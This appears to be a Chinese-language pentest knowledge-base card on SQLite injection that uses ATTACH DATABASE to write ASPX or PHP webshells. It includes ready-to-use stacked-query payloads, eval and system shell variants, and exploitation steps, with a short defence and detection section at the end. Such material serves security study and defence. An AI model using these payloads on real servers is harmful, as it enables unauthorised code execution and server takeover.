---
id: web-generic-sqli-sqlite-injection-attach-database-arbitrary-ext-webshell
title: SQLite 注入 ATTACH DATABASE 写任意后缀 ASPX/PHP WebShell：报错泄露绝对路径，堆叠建表插入脚本代码，数据库文件被当脚本解析
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-sqli-attach-database-arbitrary-ext-webshell
tags:
- sqli
- sqlite
- attach-database
- stacked-queries
- file-write
- webshell
- aspx
- php
- path-disclosure
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T06:48:10+08:00'
  notes: 已对照原文与 21 张本地图逐张核对：sqlite3 CLI ATTACH 任意后缀 23.php/23.aspx 被解析（图 04-06）、单引号报错堆栈泄露 c:\WebSite\Default.aspx.cs（图 09 行 48）、ATTACH css.aspx 堆叠注入与 pass 命令回显（图 10-11）、QueryString 参数与 POST 参数、webshell 客户端连接（图 21）均与原文一致；dedup_review 与既有 PHP PDO 代理卡差异成立（环境 ASP.NET/IIS + System.Data.SQLite vs PHP PDO+curl 代理；直接注入 vs 代理响应体投递；报错取路径 vs 固定路径）
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-injection-attach-database-arbitrary-ext-webshell/
draft: false
kb_aliases:
- SQLite 注入写 WebShell
- SQLite ATTACH DATABASE 写马
- SQLite 注入 Getshell
- SQLite 任意后缀数据库文件
- ATTACH DATABASE aspx webshell
- sqlite3 ATTACH DATABASE webshell
- SQLite 报错取绝对路径
---

## 一句话结论

SQLite 数据库就是一个文件，`ATTACH DATABASE '路径' AS 别名` 能在任意路径创建任意后缀的数据库文件；当注入点可执行堆叠语句时，用 `';ATTACH DATABASE 'c:\WebSite\css.aspx' AS pwn;create TABLE pwn.exp (dataz text);insert INTO pwn.exp (dataz) VALUES ('<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>');--` 在 Web 根生成内含 ASPX/PHP 代码的“数据库文件”，直接访问该文件，Web 服务器按后缀把其中的代码当 ASPX/PHP 解析执行，得到 WebShell。输入单引号触发数据库报错，堆栈可直接泄露 Web 绝对路径（`c:\WebSite\Default.aspx.cs`）。

## 原理

- **SQLite 库文件 = 单文件且可 ATTACH**：SQLite 零配置，库即磁盘文件（原文 `sqlite3.exe aa.db`、`ATTACH DATABASE 'd:\sqlite\bb.db' AS a;`）。`ATTACH DATABASE '路径' AS 别名` 在路径不存在时创建新库文件并绑定逻辑别名，之后可在别名库上 `CREATE TABLE`、`INSERT`。
- **任意后缀 + 文件内容即代码**：`ATTACH DATABASE 'd:\sqlite\23.php' AS test;create TABLE test.exp (dataz text);insert INTO test.exp (dataz) VALUES ('<?php phpinfo();?>');` 生成的 `23.php` 是“SQLite format 3 文件头 + 页结构 + 表中按原格式存放的文本”（原文：表的内容都以原格式存储）。放进 PHP Web 目录访问 `http://target/23.php`，PHP 会扫描并执行文件里的 `<?php ... ?>`，出现 phpinfo 页面（图 05）。同理写 `.aspx` 并插入 ASPX 指令 `<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>`，IIS/ASP.NET 解析该文件，`pass` 参数被 `eval` 执行（图 06 以 `%u` 编码的 `pass` 返回 `>SUCCESS`）。
- **为什么注入可落盘**：原文 ASPX 示例把输入拼进 `select UserPassword from Users where UserName='" + TextBox1.Text.Trim() + "'"`，驱动（System.Data.SQLite）实际支持分号堆叠。payload 以 `';` 闭合字符串，后接 `ATTACH DATABASE ...;create TABLE ...;insert ...;`，末尾 `--` 注释原查询剩余的 `'`。
- **路径来源**：输入 `'` 报错 `SQLite error unrecognized token: "''''"`，ASP.NET 错误页堆栈给出 `c:\WebSite\Default.aspx.cs`（行 48，图 09），得到 Web 根 `c:\WebSite\` 作为 ATTACH 目标目录。
- **不依赖回显**：落地文件后单独访问 `css.aspx` 即可；页面只有 `SQLite format 3@ ...` 二进制加执行回显（图 11），之后 webshell 客户端可直连（图 21）。

## 触发条件

- 数据库为 SQLite，存在把输入拼接进 SQL 的注入点；驱动/接口允许分号分隔的多条语句（PDO SQLite、System.Data.SQLite 等堆叠能力）。
- 能获知或推测 Web 根绝对路径（报错堆栈如 `c:\WebSite\Default.aspx.cs`、phpinfo、路径规律）。
- SQLite 进程对目标目录有写权限（ATTACH 创建文件）；目标目录在 Web 可达路径下。
- Web 服务器会脚本解析生成文件的后缀：IIS+ASP.NET 的 `.aspx`、PHP 的 `.php` 等；或生成任意后缀后借已有包含/解析点执行。
- 若 shell 文本直接 INSERT 落盘为空或不执行，需改用 `x'hex'` BLOB 写法（见关联卡）。

## 利用步骤

1. 在注入参数里输入 `'` 触发报错，从 ASP.NET 错误页/调试堆栈读取源码路径（如 `c:\WebSite\Default.aspx.cs:48`），推出 Web 根 `c:\WebSite\`。
2. 发送堆叠 payload 写 ASPX 马：
   `';ATTACH DATABASE 'c:\WebSite\css.aspx' AS pwn ;create TABLE pwn.exp (dataz text) ; insert INTO pwn.exp (dataz) VALUES ('<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>'); --`
3. 访问 `http://target/css.aspx?pass=Response.Write(">SUCCESS")`，页面在 SQLite 头后出现回显（图 11：`...?>SUCCESS`），说明代码被执行。
4. 用 webshell 管理客户端连接 `http://target/css.aspx`，密码参数 `pass`，执行命令/管理文件（图 21）。

## PoC

ASPX 注入 payload（原文）：

```text
';ATTACH DATABASE 'c:\WebSite\css.aspx' AS pwn ;create TABLE pwn.exp (dataz text) ; insert INTO pwn.exp (dataz) VALUES ('<%@ Page Language="Jscript"%><%eval(Request.Item["pass"],"unsafe");%>'); --
```

PHP 形态（原文 0x02 节本地 sqlite3 演示 `23.php` 插入 `<?php phpinfo();?>` 后放 Web 目录被解析）：

```text
ATTACH DATABASE 'd:\sqlite\23.php' AS test ;create TABLE test.exp (dataz text) ; insert INTO test.exp (dataz) VALUES ('<?php phpinfo();?>');
```

访问验证：

```text
http://target/css.aspx?pass=Response.Write(">SUCCESS")
```

## 变体与关联

- 同 sink 关联：[[web-generic-sqli-sqlite-attach-database-php-webshell-proxy-ssrf]]（PHP PDO+代理/SSRF 响应体投递后 ATTACH 写 `.php`；本卡为直接注入、ASPX/IIS、报错取路径）、[[web-generic-sqli-sqlite-attach-database-write-template-include]]（Node/EJS 写模板后借 include 读文件）、[[web-generic-sqli-finfo-filetype-quote-injection]]（finfo 类型描述注入→ATTACH 写 `.php`）。
- 变体：后缀按解析引擎替换（`.php`/`.aspx`/`.ashx`/`.phtml`）；壳代码换成 `<?php eval($_GET[1]);?>`、`<?php system($_POST['c']);?>`、ASPX `eval(Request.Item["pass"],"unsafe")`。
- 变体：SQLite CLI 先在本地生成任意后缀库文件，再经上传/文件写入点放进 Web 目录（同一“数据库文件当脚本解析”原理）。
- 边界：SQLite 驱动不支持堆叠时不能注入执行 ATTACH；目录不可写、后缀不解析、或 `INSERT` 文本因符号/编码落盘为空时不成立（后者见 [[web-generic-sqli-sqlite-hex-blob-literal-x-webshell-write]]）。

## 检测与防御

- 参数化查询，禁止把输入拼接进 SQL；关闭/限制多语句堆叠；错误信息不回显（关闭 customErrors/调试堆栈）。
- SQLite 连接最小权限；Web 根目录对 Web 进程只读；`open_basedir`/沙箱限制可写目录。
- 检测：请求参数出现 `ATTACH DATABASE`、`CREATE TABLE`、`INSERT INTO` 等堆叠关键词；Web 目录出现以 `SQLite format 3` 开头的 `.aspx`/`.php`/`.ashx` 等非预期脚本文件；新出现脚本文件随即被访问并伴随命令执行。
